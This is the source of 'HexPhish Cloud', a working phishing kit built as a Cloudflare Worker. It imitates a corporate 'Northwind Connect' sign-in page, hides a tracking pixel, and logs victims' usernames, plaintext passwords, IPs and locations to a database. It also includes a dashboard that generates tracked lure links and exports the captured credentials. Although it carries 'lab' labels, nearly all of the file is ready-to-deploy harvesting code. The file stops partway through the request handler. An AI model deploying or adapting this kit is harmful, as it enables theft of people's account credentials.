/**
 * HexPhish Cloud — Cloudflare Worker + D1 (SQLite).
 * Author: hexvora777
 *
 * Deploy once, then open the admin dashboard from any device at any time:
 *   https://<your-worker>.workers.dev/admin?token=<ADMIN_TOKEN>
 *
 * Bindings / config:
 *   DB            D1 database binding (tables are created automatically)
 *   ADMIN_TOKEN   secret (required) — protects /admin, /api/events, /api/export, /api/clear
 *   INGEST_TOKEN  secret (optional) — write-only token for POST /api/ingest
 *                 (falls back to ADMIN_TOKEN when unset)
 */

const PIXEL_B64 =
  "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

// ---------------------------------------------------------------- utilities

const esc = (value) =>
  String(value ?? "").replace(/[&<>"']/g, (ch) => {
    switch (ch) {
      case "&": return "&amp;";
      case "<": return "&lt;";
      case ">": return "&gt;";
      case '"': return "&quot;";
      default: return "&#39;";
    }
  });

const SECURITY_HEADERS = {
  "X-Content-Type-Options": "nosniff",
  "Referrer-Policy": "no-referrer",
  "X-Frame-Options": "DENY",
};

function htmlResponse(body, status = 200) {
  return new Response(body, {
    status,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      ...SECURITY_HEADERS,
    },
  });
}

function jsonResponse(data, status = 200, extraHeaders = {}) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
      ...SECURITY_HEADERS,
      ...extraHeaders,
    },
  });
}

function textResponse(text, status = 200) {
  return new Response(text, {
    status,
    headers: {
      "Content-Type": "text/plain; charset=utf-8",
      "Cache-Control": "no-store",
      ...SECURITY_HEADERS,
    },
  });
}

function decodeBase64(b64) {
  const binary = atob(b64);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
  return bytes;
}

function getCookie(request, name) {
  const raw = request.headers.get("Cookie") || "";
  for (const part of raw.split(";")) {
    const idx = part.indexOf("=");
    if (idx === -1) continue;
    if (part.slice(0, idx).trim() === name) {
      return part.slice(idx + 1).trim();
    }
  }
  return "";
}

function clientIp(request) {
  const direct = request.headers.get("CF-Connecting-IP");
  if (direct) return direct;
  const forwarded = request.headers.get("X-Forwarded-For") || "";
  return forwarded.split(",")[0].trim();
}

function constantTimeEqual(a, b) {
  const sa = String(a ?? "");
  const sb = String(b ?? "");
  let diff = sa.length ^ sb.length;
  const len = Math.max(sa.length, sb.length);
  for (let i = 0; i < len; i++) {
    diff |= (sa.charCodeAt(i) || 0) ^ (sb.charCodeAt(i) || 0);
  }
  return diff === 0;
}

function isAdmin(request, env) {
  const expected = env.ADMIN_TOKEN || "";
  if (!expected) return false;
  let supplied = request.headers.get("X-Admin-Token") || "";
  const auth = request.headers.get("Authorization") || "";
  if (!supplied && /^Bearer\s+/i.test(auth)) {
    supplied = auth.replace(/^Bearer\s+/i, "").trim();
  }
  if (!supplied) {
    const url = new URL(request.url);
    supplied = url.searchParams.get("token") || "";
  }
  if (!supplied) supplied = getCookie(request, "lab_admin");
  return constantTimeEqual(supplied, expected);
}

// ---------------------------------------------------------------- database

let schemaReady = false;

async function ensureSchema(db) {
  if (schemaReady) return;
  await db.batch([
    db.prepare(`
      CREATE TABLE IF NOT EXISTS events (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%dT%H:%M:%fZ', 'now')),
        kind TEXT NOT NULL,
        campaign TEXT NOT NULL DEFAULT '',
        target TEXT NOT NULL DEFAULT '',
        username TEXT NOT NULL DEFAULT '',
        password TEXT NOT NULL DEFAULT '',
        ip TEXT NOT NULL DEFAULT '',
        country TEXT NOT NULL DEFAULT '',
        city TEXT NOT NULL DEFAULT '',
        user_agent TEXT NOT NULL DEFAULT '',
        referer TEXT NOT NULL DEFAULT '',
        source TEXT NOT NULL DEFAULT '',
        raw TEXT NOT NULL DEFAULT ''
      )
    `),
    db.prepare(
      "CREATE INDEX IF NOT EXISTS idx_events_kind ON events(kind)"
    ),
    db.prepare(
      "CREATE INDEX IF NOT EXISTS idx_events_campaign ON events(campaign)"
    ),
  ]);
  // Migrate tables created by older versions (fails silently if column exists).
  for (const migration of [
    "ALTER TABLE events ADD COLUMN source TEXT NOT NULL DEFAULT ''",
    "ALTER TABLE events ADD COLUMN raw TEXT NOT NULL DEFAULT ''",
  ]) {
    try {
      await db.prepare(migration).run();
    } catch {
      /* column already exists */
    }
  }
  schemaReady = true;
}

const clamp = (value, max = 4000) => String(value ?? "").slice(0, max);

async function logEvent(env, request, row) {
  const cf = request.cf || {};
  const country = clamp(row.country || cf.country || "", 64);
  const city = clamp(cf.city || "", 128);
  const ip = clamp(row.ip || clientIp(request), 64);
  const ua = clamp(request.headers.get("User-Agent") || "", 1024);
  const referer = clamp(request.headers.get("Referer") || "", 2048);
  await env.DB.prepare(
    `INSERT INTO events (kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw)
     VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
  )
    .bind(
      row.kind,
      clamp(row.campaign || "", 300),
      clamp(row.target || "", 300),
      clamp(row.username || "", 1000),
      clamp(row.password || "", 1000),
      ip,
      country,
      city,
      ua,
      referer,
      clamp(row.source || "", 64),
      clamp(row.raw || "", 8000)
    )
    .run();
}

// ---------------------------------------------------------------- pages

function loginPage({ campaign, target }) {
  const trackPixel = `/track/open.gif?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}`;
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northwind Connect — Sign in</title>
<style>
  * { box-sizing: border-box; }
  body {
    margin: 0; min-height: 100vh; display: grid; place-items: center;
    font-family: "Segoe UI", system-ui, -apple-system, Roboto, sans-serif;
    background: linear-gradient(135deg, #0b3d6b 0%, #1268a8 55%, #3aa0d8 100%);
    padding: 24px;
  }
  .card {
    width: 100%; max-width: 380px; background: #fff; border-radius: 10px;
    padding: 34px 30px 26px; box-shadow: 0 18px 50px rgba(0, 0, 0, .35);
  }
  .logo { display: flex; align-items: center; gap: 10px; margin-bottom: 22px; }
  .logo-mark {
    width: 36px; height: 36px; border-radius: 8px; display: grid; place-items: center;
    background: #1268a8; color: #fff; font-weight: 700; font-size: 19px;
  }
  .logo-name { font-size: 19px; font-weight: 600; color: #1b1f24; letter-spacing: -.2px; }
  h1 { font-size: 22px; margin: 0 0 6px; color: #1b1f24; font-weight: 600; }
  .sub { margin: 0 0 22px; color: #5b6570; font-size: 13px; }
  label { display: block; font-size: 12px; font-weight: 600; color: #3a424b; margin-bottom: 6px; }
  input[type=email], input[type=password] {
    width: 100%; padding: 11px 12px; font-size: 14px; border: 1px solid #c9d1d9;
    border-radius: 6px; outline: none; margin-bottom: 16px; background: #fff;
  }
  input:focus { border-color: #1268a8; box-shadow: 0 0 0 3px rgba(18, 104, 168, .16); }
  .row { display: flex; align-items: center; justify-content: space-between; margin-bottom: 20px; font-size: 12.5px; }
  .row label { display: inline-flex; align-items: center; gap: 6px; margin: 0; font-weight: 400; color: #3a424b; }
  a { color: #1268a8; text-decoration: none; }
  button {
    width: 100%; padding: 11px; border: 0; border-radius: 6px; background: #1268a8;
    color: #fff; font-size: 14.5px; font-weight: 600; cursor: pointer;
  }
  button:hover { background: #0e568c; }
  .foot { margin-top: 22px; text-align: center; font-size: 11.5px; color: #8a949e; }
</style>
</head>
<body>
  <div class="card">
    <div class="logo">
      <div class="logo-mark">N</div>
      <div class="logo-name">Northwind Connect</div>
    </div>
    <h1>Sign in</h1>
    <p class="sub">Use your work account to continue to the employee portal.</p>
    <form action="/login" method="post" autocomplete="on">
      <input type="hidden" name="campaign" value="${esc(campaign)}">
      <input type="hidden" name="target" value="${esc(target)}">
      <label for="username">Work email</label>
      <input id="username" name="username" type="email" placeholder="name@northwind.example" required autofocus>
      <label for="password">Password</label>
      <input id="password" name="password" type="password" placeholder="Enter your password" required>
      <div class="row">
        <label><input type="checkbox" name="remember" checked> Keep me signed in</label>
        <a href="#">Forgot password?</a>
      </div>
      <button type="submit">Sign in</button>
    </form>
    <div class="foot">Northwind Connect · Employee SSO</div>
  </div>
  <img src="${esc(trackPixel)}" width="1" height="1" alt="" style="position:absolute;width:1px;height:1px;opacity:0">
</body>
</html>`;
}

function portalPage(user) {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northwind Employee Portal</title>
<style>
  * { box-sizing: border-box; }
  body { margin: 0; font-family: "Segoe UI", system-ui, -apple-system, Roboto, sans-serif; background: #f2f5f8; color: #1b1f24; }
  header { background: #0b3d6b; color: #fff; padding: 14px 22px; display: flex; align-items: center; justify-content: space-between; }
  .brand { display: flex; align-items: center; gap: 10px; font-weight: 600; }
  .brand-mark { width: 30px; height: 30px; border-radius: 7px; background: #3aa0d8; display: grid; place-items: center; font-weight: 700; }
  main { max-width: 860px; margin: 26px auto; padding: 0 16px; }
  .welcome { background: #fff; border-radius: 10px; padding: 22px; box-shadow: 0 4px 18px rgba(15, 40, 70, .08); margin-bottom: 18px; }
  .welcome h1 { margin: 0 0 6px; font-size: 20px; overflow-wrap: anywhere; }
  .welcome p { margin: 0; color: #5b6570; font-size: 13.5px; }
  .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 14px; }
  .tile { background: #fff; border-radius: 10px; padding: 16px 18px; box-shadow: 0 4px 18px rgba(15, 40, 70, .06); }
  .tile h2 { margin: 0 0 6px; font-size: 15px; }
  .tile p { margin: 0; color: #5b6570; font-size: 13px; line-height: 1.45; }
</style>
</head>
<body>
  <header>
    <div class="brand"><div class="brand-mark">N</div> Northwind</div>
    <div style="font-size:13px;opacity:.85">Employee Portal</div>
  </header>
  <main>
    <section class="welcome">
      <h1>Welcome, ${esc(user || "there")}</h1>
      <p>You are signed in to the Northwind intranet. Your session is active.</p>
    </section>
    <section class="grid">
      <div class="tile"><h2>Payroll</h2><p>View your latest payslip and update bank details before the end of the month.</p></div>
      <div class="tile"><h2>Time off</h2><p>Request leave and check your remaining annual allowance.</p></div>
      <div class="tile"><h2>IT Service Desk</h2><p>Report an issue, request software, or check open support tickets.</p></div>
      <div class="tile"><h2>Company Directory</h2><p>Find colleagues, teams, and office locations across the organisation.</p></div>
    </section>
  </main>
</body>
</html>`;
}

function adminPage() {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>Captures — HexPhish</title>
<style>
  * { box-sizing: border-box; }
  html, body { margin: 0; background: #0d1117; color: #e6edf3; font-family: "Segoe UI", system-ui, -apple-system, Roboto, sans-serif; }
  body { padding-bottom: 40px; }
  header {
    position: sticky; top: 0; z-index: 5; background: rgba(13, 17, 23, .96);
    border-bottom: 1px solid #21262d; padding: 12px 14px; display: flex;
    align-items: center; justify-content: space-between; gap: 10px;
  }
  header h1 { font-size: 16px; margin: 0; font-weight: 600; }
  .sub { color: #8b949e; font-size: 11.5px; margin-top: 2px; }
  main { max-width: 900px; margin: 0 auto; padding: 12px 14px 0; }
  .gate { max-width: 360px; margin: 60px auto; background: #161b22; border: 1px solid #30363d; border-radius: 12px; padding: 22px; }
  .gate h2 { margin: 0 0 6px; font-size: 17px; }
  .gate p { margin: 0 0 16px; color: #8b949e; font-size: 13px; }
  input, select {
    width: 100%; padding: 10px 11px; font-size: 14px; color: #e6edf3; background: #0d1117;
    border: 1px solid #30363d; border-radius: 8px; outline: none;
  }
  input:focus, select:focus { border-color: #388bfd; }
  button, .btn {
    display: inline-flex; align-items: center; justify-content: center; gap: 6px;
    padding: 9px 13px; font-size: 13px; font-weight: 600; color: #e6edf3; background: #21262d;
    border: 1px solid #30363d; border-radius: 8px; cursor: pointer; text-decoration: none;
  }
  button:active, .btn:active { transform: scale(.98); }
  button.primary { background: #1f6feb; border-color: #1f6feb; color: #fff; width: 100%; padding: 11px; }
  button.danger { color: #ff7b72; }
  .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(58px, 1fr)); gap: 6px; margin: 12px 0; }
  .stat { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 10px 6px; text-align: center; }
  .stat .n { font-size: 18px; font-weight: 700; line-height: 1.15; }
  .stat .l { font-size: 10.5px; color: #8b949e; text-transform: uppercase; letter-spacing: .4px; margin-top: 3px; }
  .stat.cred .n { color: #ff7b72; }
  .stat.click .n { color: #e3b341; }
  .stat.open .n { color: #79c0ff; }
  .stat.visit .n { color: #c49bff; }
  .toolbar { display: flex; flex-wrap: wrap; gap: 8px; margin: 12px 0; }
  .toolbar select, .toolbar input { flex: 1 1 130px; width: auto; }
  .panel { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 12px; margin-bottom: 12px; }
  .panel h3 { margin: 0 0 8px; font-size: 13px; color: #c9d1d9; font-weight: 600; }
  .panel .row { display: flex; gap: 8px; flex-wrap: wrap; }
  .panel .row input { flex: 1 1 120px; }
  .link-out { display: flex; gap: 8px; margin-top: 8px; }
  .link-out input { font-size: 12px; font-family: ui-monospace, Menlo, Consolas, monospace; }
  .events { display: flex; flex-direction: column; gap: 10px; }
  .event { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 11px 12px; }
  .event.credential { border-left: 3px solid #f85149; }
  .event.click { border-left: 3px solid #d29922; }
  .event.open { border-left: 3px solid #388bfd; }
  .ev-head { display: flex; align-items: center; justify-content: space-between; gap: 8px; margin-bottom: 8px; }
  .badge { font-size: 10.5px; font-weight: 700; text-transform: uppercase; letter-spacing: .5px; padding: 2px 8px; border-radius: 20px; }
  .badge.credential { background: #4a1519; color: #ff8e8e; }
  .badge.click { background: #3a2f12; color: #f0c96a; }
  .badge.open { background: #12303f; color: #7bd0f0; }
  .badge.visit { background: #2a1a3f; color: #c49bff; }
  .event.visit { border-left: 3px solid #8957e5; }
  .raw { margin-top: 7px; padding: 7px 9px; background: #0d1117; border: 1px solid #21262d; border-radius: 6px; color: #9aa5b1; font-size: 11px; white-space: pre-wrap; overflow-wrap: anywhere; font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; }
  .time { color: #8b949e; font-size: 11px; }
  .kw { display: grid; grid-template-columns: 82px 1fr; gap: 4px 10px; font-size: 13px; }
  .kw .k { color: #8b949e; font-size: 11.5px; padding-top: 1px; }
  .kw .v { overflow-wrap: anywhere; white-space: pre-wrap; }
  .mono { font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; }
  .pw { color: #ffb86b; font-weight: 600; font-size: 14px; }
  .ua { margin-top: 7px; padding-top: 7px; border-top: 1px dashed #30363d; color: #8b949e; font-size: 11px; overflow-wrap: anywhere; }
  .empty { text-align: center; color: #8b949e; padding: 34px 0; font-size: 13.5px; }
  .toast { position: fixed; left: 50%; bottom: 22px; transform: translateX(-50%); background: #1f6feb; color: #fff; font-size: 13px; padding: 9px 16px; border-radius: 20px; opacity: 0; pointer-events: none; transition: opacity .2s; z-index: 20; }
  .toast.show { opacity: 1; }
  .foot { color: #6e7681; font-size: 11px; text-align: center; margin-top: 16px; }
  @media (min-width: 640px) { .kw { grid-template-columns: 90px 1fr; } }
</style>
</head>
<body>
  <header>
    <div>
      <h1>HexPhish · Captures</h1>
      <div class="sub" id="updated">Cloud dashboard · loading…</div>
    </div>
    <button id="refreshBtn" type="button">Refresh</button>
  </header>

  <div id="gate" class="gate" hidden>
    <h2>Admin token</h2>
    <p id="gateMsg">Enter the ADMIN_TOKEN you configured on the Worker.</p>

    <form id="gateForm">
      <input id="tokenInput" type="password" placeholder="Admin token" autocomplete="off" required>
      <button class="primary" type="submit" style="margin-top:12px">Open dashboard</button>
    </form>
  </div>

  <main id="app" hidden>
    <div class="stats">
      <div class="stat cred"><div class="n" id="stCred">0</div><div class="l">Creds</div></div>
      <div class="stat click"><div class="n" id="stClick">0</div><div class="l">Clicks</div></div>
      <div class="stat open"><div class="n" id="stOpen">0</div><div class="l">Opens</div></div>
      <div class="stat visit"><div class="n" id="stVisit">0</div><div class="l">Visits</div></div>
      <div class="stat"><div class="n" id="stTotal">0</div><div class="l">Total</div></div>
    </div>

    <div class="toolbar">
      <select id="fKind">
        <option value="all">All events</option>
        <option value="credential">Credentials</option>
        <option value="click">Clicks</option>
        <option value="open">Opens</option>
        <option value="visit">Visits</option>
      </select>
      <select id="fSource">
        <option value="all">All sources</option>
        <option value="worker">Worker</option>
        <option value="pyphisher">PyPhisher</option>
        <option value="other">Other</option>
      </select>
      <select id="fCampaign"><option value="all">All campaigns</option></select>
      <input id="fSearch" type="search" placeholder="Search user, password, IP…">
    </div>

    <div class="panel">
      <h3>Tracked link generator</h3>
      <div class="row">
        <input id="genCampaign" placeholder="Campaign (e.g. payroll-q1)" value="test">
        <input id="genTarget" placeholder="Target label / email" value="demo@example.com">
      </div>
      <div class="link-out">
        <input id="genLink" readonly>
        <button id="copyLink" type="button">Copy</button>
      </div>
    </div>

    <div class="panel">
      <h3>Actions</h3>
      <div class="row">
        <a class="btn" id="exportCsv" href="#">Export CSV</a>
        <a class="btn" id="exportJson" href="#" >Export JSON</a>
        <a class="btn" id="openLogin" href="/login?c=test&u=preview" target="_blank" rel="noopener">Preview page</a>
        <button class="btn danger" id="clearBtn" type="button">Clear log</button>
      </div>
    </div>

    <div class="events" id="events"></div>
    <div class="foot">HexPhish · auto-refreshes every 5 seconds · data stored in Cloudflare D1</div>
  </main>

  <div class="toast" id="toast"></div>

<script>
(function () {
  var params = new URLSearchParams(location.search);
  var token = params.get("token") || sessionStorage.getItem("lab_admin_token") || "";
  if (params.get("token")) {
    sessionStorage.setItem("lab_admin_token", params.get("token"));
    history.replaceState(null, "", location.pathname);
  }

  var gate = document.getElementById("gate");
  var app = document.getElementById("app");
  var gateMsg = document.getElementById("gateMsg");
  var toastEl = document.getElementById("toast");
  var state = { events: [], stats: {}, campaigns: [] };
  var timer = null;
  var toastTimer = null;

  function toast(msg) {
    toastEl.textContent = msg;
    toastEl.classList.add("show");
    clearTimeout(toastTimer);
    toastTimer = setTimeout(function () { toastEl.classList.remove("show"); }, 1800);
  }

  function showGate(msg) {
    gate.hidden = false;
    app.hidden = true;
    if (msg) gateMsg.textContent = msg;
    if (timer) { clearInterval(timer); timer = null; }
  }

  function showApp() {
    gate.hidden = true;
    app.hidden = false;
  }

  async function api(path, opts) {
    opts = opts || {};
    var headers = Object.assign({}, opts.headers || {}, { "Authorization": "Bearer " + token });
    var res = await fetch(path, Object.assign({}, opts, { headers: headers }));
    if (res.status === 401) { showGate("Invalid admin token. Enter the correct token."); throw new Error("unauthorized"); }
    if (!res.ok) throw new Error("HTTP " + res.status);
    return res;
  }

  function fmtTime(iso) {
    try {
      var d = new Date(iso);
      if (isNaN(d.getTime())) return iso;
      return d.toLocaleString();
    } catch (e) { return iso; }
  }

  function el(tag, cls, text) {
    var node = document.createElement(tag);
    if (cls) node.className = cls;
    if (text !== undefined && text !== null) node.textContent = String(text);
    return node;
  }

  function addField(parent, key, value, valueCls) {
    parent.appendChild(el("div", "k", key));
    parent.appendChild(el("div", "v" + (valueCls ? " " + valueCls : ""), value || "—"));
  }

  function eventCard(ev) {
    var card = el("div", "event " + ev.kind);
    var head = el("div", "ev-head");
    head.appendChild(el("span", "badge " + ev.kind, ev.kind));
    head.appendChild(el("span", "time", fmtTime(ev.created_at)));
    card.appendChild(head);

    var kw = el("div", "kw");
    addField(kw, "Campaign", ev.campaign, "mono");
    addField(kw, "Target", ev.target, "mono");
    if (ev.kind === "credential") {
      addField(kw, "Username", ev.username, "mono");
      addField(kw, "Password", ev.password, "mono pw");
    }
    addField(kw, "IP", ev.ip, "mono");
    var place = [ev.city, ev.country].filter(Boolean).join(", ");
    if (place) addField(kw, "Location", place, "");
    if (ev.source) addField(kw, "Source", ev.source, "mono");
    card.appendChild(kw);

    if (ev.raw) {
      var raw = el("div", "raw", ev.raw);
      card.appendChild(raw);
    }
    if (ev.user_agent) {
      card.appendChild(el("div", "ua", ev.user_agent));
    }
    return card;
  }

  function render() {
    var cred = Number(state.stats.credential || 0);
    document.getElementById("stCred").textContent = cred;
    document.getElementById("stClick").textContent = Number(state.stats.click || 0);
    document.getElementById("stOpen").textContent = Number(state.stats.open || 0);
    document.getElementById("stVisit").textContent = Number(state.stats.visit || 0);
    document.getElementById("stTotal").textContent = Number(state.stats.total || 0);
    document.getElementById("updated").textContent = "HexPhish cloud · updated " + new Date().toLocaleTimeString();

    var kind = document.getElementById("fKind").value;
    var src = document.getElementById("fSource").value;
    var camp = document.getElementById("fCampaign").value;
    var q = document.getElementById("fSearch").value.trim().toLowerCase();

    var campSel = document.getElementById("fCampaign");
    var current = campSel.value;
    while (campSel.options.length > 1) campSel.remove(1);
    state.campaigns.forEach(function (c) {
      var opt = document.createElement("option");
      opt.value = c; opt.textContent = c;
      campSel.appendChild(opt);
    });
    campSel.value = state.campaigns.indexOf(current) !== -1 || current === "all" ? current : "all";
    camp = campSel.value;

    var list = state.events.filter(function (ev) {
      if (kind !== "all" && ev.kind !== kind) return false;
      var evSrc = ev.source || "worker";
      if (src === "other") {
        if (evSrc === "worker" || evSrc === "pyphisher") return false;
      } else if (src !== "all" && evSrc !== src) {
        return false;
      }
      if (camp !== "all" && ev.campaign !== camp) return false;
      if (q) {
        var hay = [ev.username, ev.password, ev.target, ev.campaign, ev.ip, ev.country, ev.city, ev.user_agent, ev.source, ev.raw].join(" ").toLowerCase();
        if (hay.indexOf(q) === -1) return false;
      }
      return true;
    });

    var wrap = document.getElementById("events");
    wrap.textContent = "";
    if (!list.length) {
      wrap.appendChild(el("div", "empty", "No events match. Share a tracked link or open the preview page to test."));
      return;
    }
    list.forEach(function (ev) { wrap.appendChild(eventCard(ev)); });
  }

  async function load() {
    try {
      var res = await api("/api/events?limit=500");
      var data = await res.json();
      state.events = data.events || [];
      state.stats = data.stats || {};
      state.campaigns = data.campaigns || [];
      showApp();
      render();
    } catch (err) {
      if (String(err.message) !== "unauthorized") {
        document.getElementById("updated").textContent = "Load failed: " + err.message;
      }
    }
  }

  function updateGenLink() {
    var c = document.getElementById("genCampaign").value.trim();
    var u = document.getElementById("genTarget").value.trim();
    var origin = location.origin;
    var link = origin + "/track/click?c=" + encodeURIComponent(c) + "&u=" + encodeURIComponent(u);
    document.getElementById("genLink").value = link;
  }

  function setExportLinks() {
    var t = encodeURIComponent(token);
    document.getElementById("exportCsv").href = "/api/export?format=csv&token=" + t;
    document.getElementById("exportJson").href = "/api/export?format=json&token=" + t;
  }

  function start() {
    setExportLinks();
    load();
    if (timer) clearInterval(timer);
    timer = setInterval(load, 5000);
  }

  document.getElementById("gateForm").addEventListener("submit", function (e) {
    e.preventDefault();
    token = document.getElementById("tokenInput").value.trim();
    if (!token) return;
    sessionStorage.setItem("lab_admin_token", token);
    start();
  });

  document.getElementById("refreshBtn").addEventListener("click", function () { load(); toast("Refreshed"); });
  document.getElementById("fKind").addEventListener("change", render);
  document.getElementById("fSource").addEventListener("change", render);
  document.getElementById("fCampaign").addEventListener("change", render);
  document.getElementById("fSearch").addEventListener("input", render);
  document.getElementById("genCampaign").addEventListener("input", updateGenLink);
  document.getElementById("genTarget").addEventListener("input", updateGenLink);

  document.getElementById("copyLink").addEventListener("click", async function () {
    var input = document.getElementById("genLink");
    try {
      await navigator.clipboard.writeText(input.value);
      toast("Link copied");
    } catch (e) {
      input.select();
      try { document.execCommand("copy"); toast("Link copied"); }
      catch (e2) { toast("Copy failed — long-press the link"); }
    }
  });

  document.getElementById("clearBtn").addEventListener("click", async function () {
    if (!confirm("Delete all captured events? This cannot be undone.")) return;
    try {
      await api("/api/clear", { method: "POST" });
      toast("Log cleared");
      load();
    } catch (e) { toast("Clear failed: " + e.message); }
  });

  updateGenLink();

  if (!token) {
    showGate();
  } else {
    start();
  }
})();
</script>
</body>
</html>`;
}

// ---------------------------------------------------------------- CSV

function csvCell(value) {
  const s = value === null || value === undefined ? "" : String(value);
  if (/[",\r\n]/.test(s)) return '"' + s.replace(/"/g, '""') + '"';
  return s;
}

// ---------------------------------------------------------------- handler

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method.toUpperCase();

    if (path === "/healthz") return textResponse("ok");

    if (!env.DB) {
      return textResponse(
        "Configuration error: D1 database binding 'DB' is missing. Add it in Worker Settings → Bindings.",
        500
      );
    }

    try {
      await ensureSchema(env.DB);
    } catch (err) {
      return textResponse("Database error: " + (err && err.message ? err.message : String(err)), 500);
    }

    // ---- victim-facing routes ----

    if (path === "/" && method === "GET") {
      return Response.redirect(url.origin + "/login", 302);
    }

    if (path === "/login" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      return htmlResponse(loginPage({ campaign, target }));
    }

    if (path === "/login" && method === "POST") {
      let form;
      try {
        form = await request.formData();
      } catch {
        return textResponse("Bad Request", 400);
      }
      const username = String(form.get("username") || form.get("email") || "").trim();
      const password = String(form.get("password") || "");
      const campaign = String(form.get("campaign") || url.searchParams.get("c") || "");
      const target = String(form.get("target") || url.searchParams.get("u") || "");
      await logEvent(env, request, {
        kind: "credential",
        campaign,
        target,
        username,
        password,
      });
      const headers = new Headers({
        Location: "/portal",
        "Cache-Control": "no-store",
        ...SECURITY_HEADERS,
      });
      headers.append(
        "Set-Cookie",
        `lab_session=${crypto.randomUUID()}; Path=/; HttpOnly; SameSite=Lax`
      );
      headers.append(
        "Set-Cookie",
        `lab_user=${encodeURIComponent(username)}; Path=/; SameSite=Lax`
      );
      return new Response(null, { status: 302, headers });
    }

    if (path === "/portal" && method === "GET") {
      let user = getCookie(request, "lab_user");
      try {
        user = decodeURIComponent(user);
      } catch {
        /* keep raw */
      }
      return htmlResponse(portalPage(user));
    }

    if (path === "/track/open.gif" && method === "GET") {
      await logEvent(env, request, {
        kind: "open",
        campaign: url.searchParams.get("c") || "",
        target: url.searchParams.get("u") || "",
      });
      return new Response(decodeBase64(PIXEL_B64), {
        status: 200,
        headers: {
          "Content-Type": "image/gif",
          "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0",
          "Pragma": "no-cache",
          ...SECURITY_HEADERS,
        },
      });
    }

    if (path === "/track/click" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      await logEvent(env, request, { kind: "click", campaign, target });
      const dest =
        "/login?c=" +
        encodeURIComponent(campaign) +
        "&u=" +
        encodeURIComponent(target);
      return new Response(null, {
        status: 302,
        headers: { Location: dest, "Cache-Control": "no-store", ...SECURITY_HEADERS },
      });
    }

    // ---- admin routes ----

    if (path === "/admin" && method === "GET") {
      if (!env.ADMIN_TOKEN) {
        return textResponse(
          "Configuration error: ADMIN_TOKEN secret is not set. Add it in Worker Settings → Variables and Secrets.",
          500
        );
      }
      return htmlResponse(adminPage());
    }

    if (path === "/api/events" && method === "GET") {
      if (!isAdmin(request, env)) {
        return jsonResponse({ error: "unauthorized" }, 401, {
          "WWW-Authenticate": 'Bearer realm="phishing-lab"',
        });
      }
      const where = [];
      const params = [];
      const kind = url.searchParams.get("kind");
      if (kind) {
        where.push("kind = ?");
        params.push(kind);
      }
      const campaign = url.searchParams.get("campaign");
      if (campaign) {
        where.push("campaign = ?");
        params.push(campaign);
      }
      const source = url.searchParams.get("source");
      if (source) {
        where.push("source = ?");
        params.push(source);
      }
      let limit = parseInt(url.searchParams.get("limit") || "300", 10);
      if (!Number.isFinite(limit) || limit < 1) limit = 300;
      if (limit > 2000) limit = 2000;

      const sql =
        "SELECT id, created_at, kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw FROM events " +
        (where.length ? "WHERE " + where.join(" AND ") + " " : "") +
        "ORDER BY id DESC LIMIT ?";
      const events = await env.DB.prepare(sql).bind(...params, limit).all();
      const statRows = await env.DB.prepare(
        "SELECT kind, COUNT(*) AS n FROM events GROUP BY kind"
      ).all();
      const campaignRows = await env.DB.prepare(
        "SELECT DISTINCT campaign FROM events WHERE campaign != '' ORDER BY campaign"
      ).all();

      const stats = { credential: 0, click: 0, open: 0, visit: 0, total: 0 };
      for (const row of statRows.results || []) {
        stats[row.kind] = Number(row.n);
        stats.total += Number(row.n);
      }
      const campaigns = (campaignRows.results || []).map((r) => r.campaign);

      return jsonResponse({
        events: events.results || [],
        stats,
        campaigns,
      });
    }

    if (path === "/api/export" && method === "GET") {
      if (!isAdmin(request, env)) {
        return jsonResponse({ error: "unauthorized" }, 401, {
          "WWW-Authenticate": 'Bearer realm="phishing-lab"',
        });
      }
      const rows = await env.DB.prepare(
        "SELECT id, created_at, kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw FROM events ORDER BY id DESC LIMIT 10000"
      ).all();
      const results = rows.results || [];
      const format = (url.searchParams.get("format") || "json").toLowerCase();

      if (format === "csv") {
        const cols = [
          "id", "created_at", "kind", "campaign", "target", "username",
          "password", "ip", "country", "city", "user_agent", "referer",
          "source", "raw",
        ];
        const lines = [cols.join(",")];
        for (const row of results) {
          lines.push(cols.map((c) => csvCell(row[c])).join(","));
        }
        return new Response("\uFEFF" + lines.join("\r\n"), {
          status: 200,
          headers: {
            "Content-Type": "text/csv; charset=utf-8",
            "Content-Disposition": 'attachment; filename="captures.csv"',
            "Cache-Control": "no-store",
            ...SECURITY_HEADERS,
          },
        });
      }

      return new Response(JSON.stringify({ exported_at: new Date().toISOString(), events: results }, null, 2), {
        status: 200,
        headers: {
          "Content-Type": "application/json; charset=utf-8",
          "Content-Disposition": 'attachment; filename="captures.json"',
          "Cache-Control": "no-store",
          ...SECURITY_HEADERS,
        },
      });
    }

